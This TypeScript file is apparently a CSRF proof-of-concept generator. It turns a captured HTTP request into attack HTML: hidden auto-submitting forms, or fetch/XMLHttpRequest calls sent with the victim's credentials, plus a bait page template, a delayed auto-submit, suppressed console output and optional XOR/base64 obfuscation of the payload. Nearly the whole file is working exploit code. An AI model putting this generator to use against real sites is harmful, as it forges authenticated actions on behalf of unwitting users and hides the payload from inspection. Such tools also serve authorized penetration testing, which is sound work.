import he from "he";

export enum MODE {
  XML_HTTP_REQUEST,
  FETCH,
  FORM,
  JSON
}

export interface RequestData {
  url: string;
  method: string;
  headers: Record<string, string>;
  body: string;
}

export interface GeneratorData {
  // Single request data
  url: string;
  method: string;
  headers: Record<string, string>;
  body: string;
  
  // Multiple request support
  multipleRequests?: RequestData[];
  isMultiRequest: boolean;

  mode: MODE;
  autoSubmit: boolean;
  visible: boolean;
  useTemplate: boolean;
  template: string | undefined;
  className: string;
  encrypt: boolean;
  encryptionKey: string;
  submitDelay: number;
  validate: boolean;
  buttonText: string;
  hideConsole: boolean;
}

export class Generator {
  
  /**
   * Encrypts a string using a simple XOR cipher with the provided key
   * @param text Text to encrypt
   * @param key Encryption key
   * @returns Encrypted text in base64 format
   */
  public static encryptPayload(text: string, key: string): string {
    if (!text || !key) return text;
    
    let result = '';
    for (let i = 0; i < text.length; i++) {
      result += String.fromCharCode(text.charCodeAt(i) ^ key.charCodeAt(i % key.length));
    }
    
    // Convert to base64 for safe embedding in HTML
    return Buffer.from(result).toString('base64');
  }
  
  /**
   * Generates decryption JavaScript code to be included in the payload
   * @param key Encryption key
   * @returns JavaScript code for decryption
   */
  public static generateDecryptionCode(key: string): string {
    return `
    function decryptPayload(encryptedText, key) {
      // Decode base64
      const base64Decoded = atob(encryptedText);
      let result = '';
      
      // XOR decrypt
      for (let i = 0; i < base64Decoded.length; i++) {
        result += String.fromCharCode(base64Decoded.charCodeAt(i) ^ key.charCodeAt(i % key.length));
      }
      
      return result;
    }
    `;
  }

  public static forbiddenHeaders = [
    "accept-charset",
    "accept-encoding",
    "access-control-request-headers",
    "access-control-request-method",
    "connection",
    "content-length",
    "cookie",
    "cookie2",
    "date",
    "dnt",
    "expect",
    "feature-policy",
    "host",
    "keep-alive",
    "origin",
    "referer",
    "te",
    "trailer",
    "transfer-encoding",
    "upgrade",
    "via"
  ];
  public static forbiddenHeaderPrefixes = ["proxy-", "sec-"];
  public static forbiddenHeaderPrefixRegex = Generator.forbiddenHeaderPrefixes.map(k => k += ".*").join("|");

  public static PLACEHOLDER = "{{CONTENT}}";
  public static DEFAULT_TEMPLATE = `<!DOCTYPE html><html><head><title>Hi There</title></head><body><h1>DO NOT CLICK THE BUTTON</h1>${Generator.PLACEHOLDER}</body></html>`

  public static DEFAULT_CLASS = "csrf-input";

  /**
   * Generates a JSON representation of the request data
   * @param data Generator data
   * @returns JSON string with request details
   */
  public static generateJSON(data: GeneratorData): string {
    const allowedHeaders = Generator.filterAllowedHeaders(data.headers);
    
    const jsonPayload = {
      url: data.url,
      method: data.method,
      headers: allowedHeaders,
      body: data.body,
      contentType: Generator.getContentType(data.headers)
    };
    
    return JSON.stringify(jsonPayload, null, 2);
  }
  
  public static generateXMLHttpRequest(data: GeneratorData): string {
    let htmlPayload = "";
    const buttonText = data.buttonText || 'Submit';
    const submitBtn = `const btn = document.createElement("button");btn.onclick=submit;btn.textContent="${buttonText}";`;
    htmlPayload += `<script>`;

    const allowedHeaders = Generator.filterAllowedHeaders(data.headers);

    htmlPayload += `function submit(){
      const xhr = new XMLHttpRequest();
      xhr.open('${data.method}', '${data.url}', true);
      xhr.withCredentials = true;
      
      // Set headers
      ${Object.keys(allowedHeaders).map(header => `xhr.setRequestHeader('${header}', '${allowedHeaders[header]}');`).join('\n      ')}
      
      ${!data.hideConsole ? `xhr.onload = function() {
        console.log('Status:', xhr.status);
        console.log('Response:', xhr.responseText);
      };
      
      xhr.onerror = function() {
        console.error('Request failed');
      };` : ''}
      
      xhr.send('${data.body}');
    }`;
    
    // Use submitDelay if autoSubmit is enabled
    if (data.autoSubmit) {
      htmlPayload += `setTimeout(function() { submit(); }, ${data.submitDelay || 500});`;
    } else {
      htmlPayload += submitBtn + "document.body.append(btn);";
    }
    
    htmlPayload += `</script>`;

    return htmlPayload;
  }

  public static generate(data: GeneratorData): string {

    let htmlPayload = "";
    const contentTYpe = Generator.getContentType(data.headers);
    
    // If JSON mode is selected, return JSON representation
    if (data.mode === MODE.JSON) {
      return Generator.generateJSON(data);
    }
    
    // Add decryption code if encryption is enabled
    if (data.encrypt && data.encryptionKey) {
      htmlPayload += `<script>${Generator.generateDecryptionCode(data.encryptionKey)}</script>`;
    }

    if (data.mode === MODE.FORM) {
      if (Generator.isFormSubmitPossible(data.method, contentTYpe)) {
        const formPayload = Generator.generateForm(data);
        // Encrypt form payload if encryption is enabled
        if (data.encrypt && data.encryptionKey) {
          const encryptedPayload = Generator.encryptPayload(formPayload, data.encryptionKey);
          htmlPayload += `<script>document.write(decryptPayload("${encryptedPayload}", "${data.encryptionKey}"));</script>`;
        } else {
          htmlPayload += formPayload;
        }
      } else {
        throw "Cannot do the request with a form. Please use fetch mode";
      }
    }
    else if (data.mode === MODE.XML_HTTP_REQUEST) {
      const xhrPayload = Generator.generateXMLHttpRequest(data);
      // Encrypt XHR payload if encryption is enabled
      if (data.encrypt && data.encryptionKey) {
        const encryptedPayload = Generator.encryptPayload(xhrPayload, data.encryptionKey);
        htmlPayload += `<script>document.write(decryptPayload("${encryptedPayload}", "${data.encryptionKey}"));</script>`;
      } else {
        htmlPayload += xhrPayload;
      }
    }
    else {
      const fetchPayload = Generator.generateFetch(data);
      // Encrypt fetch payload if encryption is enabled
      if (data.encrypt && data.encryptionKey) {
        const encryptedPayload = Generator.encryptPayload(fetchPayload, data.encryptionKey);
        htmlPayload += `<script>document.write(decryptPayload("${encryptedPayload}", "${data.encryptionKey}"));</script>`;
      } else {
        htmlPayload += fetchPayload;
      }
    }

    if (data.template) {
      if (data.template.includes(Generator.PLACEHOLDER))
        htmlPayload = data.template.replace(Generator.PLACEHOLDER, htmlPayload);
    }
    else if (data.useTemplate)
      htmlPayload = Generator.DEFAULT_TEMPLATE.replace(Generator.PLACEHOLDER, htmlPayload);

    return htmlPayload;
  }

  public static isFormSubmitPossible(method: string, contentType: string): boolean {
    //multipart/form-data needs to be with fetch

    const contentTypeAllowed = /*contentType === "multipart/form-data" ||*/ contentType === "text/plain" || contentType === "application/x-www-form-urlencoded";
    const methodAllowed = method.toLowerCase() === "get" || method.toLowerCase() === "post";
    return contentTypeAllowed && methodAllowed;
  }

  public static getContentType(headers: Record<string, string>): string {
    const key = Object.keys(headers).find(k => k.toLowerCase() === "content-type");
    if (!key) return "";
    return headers[key];
  }

  public static generateFetch(data: GeneratorData): string {
    let htmlPayload = "";
    const buttonText = data.buttonText || 'Submit';
    const submitBtn = `const btn = document.createElement("button");btn.onclick=submit;btn.textContent="${buttonText}";`;
    htmlPayload += `<script>`;

    const allowedHeaders = Generator.filterAllowedHeaders(data.headers);

    htmlPayload += `function submit(){fetch('${data.url}', {credentials: 'include', method: '${data.method}', headers: ${JSON.stringify(allowedHeaders)}, body:'${data.body}'})${data.hideConsole ? '' : '.then(r => console.log(r)).catch(err => console.log(err))'};}`;
    
    // Use submitDelay if autoSubmit is enabled
    if (data.autoSubmit) {
      htmlPayload += `setTimeout(function() { submit(); }, ${data.submitDelay || 500});`;
    } else {
      htmlPayload += submitBtn + "document.body.append(btn);";
    }
    
    htmlPayload += `</script>`;

    return htmlPayload;
  }

  public static filterAllowedHeaders(headers: Record<string, string>) {
    const allowedHeaders: Record<string, string> = {};
    Object.keys(headers).forEach((k) => {
      if (!Generator.forbiddenHeaders.includes(k.toLowerCase())) { //not a forbidden header... check the prefix
        if (!k.toLowerCase().match(Generator.forbiddenHeaderPrefixRegex))
          allowedHeaders[k] = headers[k];
      }
    });

    return allowedHeaders;
  }

  public static formParse(body: string, decode = true): Record<string, string> {
    const decodedData: Record<string, string> = {};
    body.split("&").forEach(p => {
      const dec = p.split("=");
      if (decode)
        decodedData[decodeURIComponent(dec[0].replace("+", " "))] = decodeURIComponent(dec[1].replace("+", " "));
      else
        decodedData[dec[0]] = dec[1];

    });

    return decodedData;
  }

  public static generateFormTag(name: string, value: string, visible: boolean, htmlclass: string): string {
    const type = visible ? "text" : "hidden";
    const classname = htmlclass || Generator.DEFAULT_CLASS;
    const htmlEncodedKey = he.encode(name);

    let htmlPayload = "";

    if (visible) htmlPayload += htmlEncodedKey; //input label
    htmlPayload += `<input id='${htmlEncodedKey}' name='${htmlEncodedKey}' type='${type}' value='${he.encode(value)}' class='${classname}' /><br>`;

    return htmlPayload;
  }

  public static generateForm(data: GeneratorData): string {
    let htmlPayload = "";
    const contentType = Generator.getContentType(data.headers);

    htmlPayload += `<form id="csrf" name="csrf" action="${data.url}" method="${data.method}" enctype="${contentType}">`;
    const decode = contentType === "application/x-www-form-urlencoded";

    const decodedData = Generator.formParse(data.body, decode);

    Object.keys(decodedData).forEach(k => {
      htmlPayload += Generator.generateFormTag(k, decodedData[k], data.visible, data.className);
    });

    if (data.autoSubmit) {
      htmlPayload += `<script>setTimeout(function() { document.getElementById('csrf').submit(); }, ${data.submitDelay || 500});</script>`;
    } else {
      const buttonText = data.buttonText || 'Submit';
      htmlPayload += `<input type='submit' value='${buttonText}'>`;
    }
    htmlPayload += "</form>";

    return htmlPayload;
  }
}
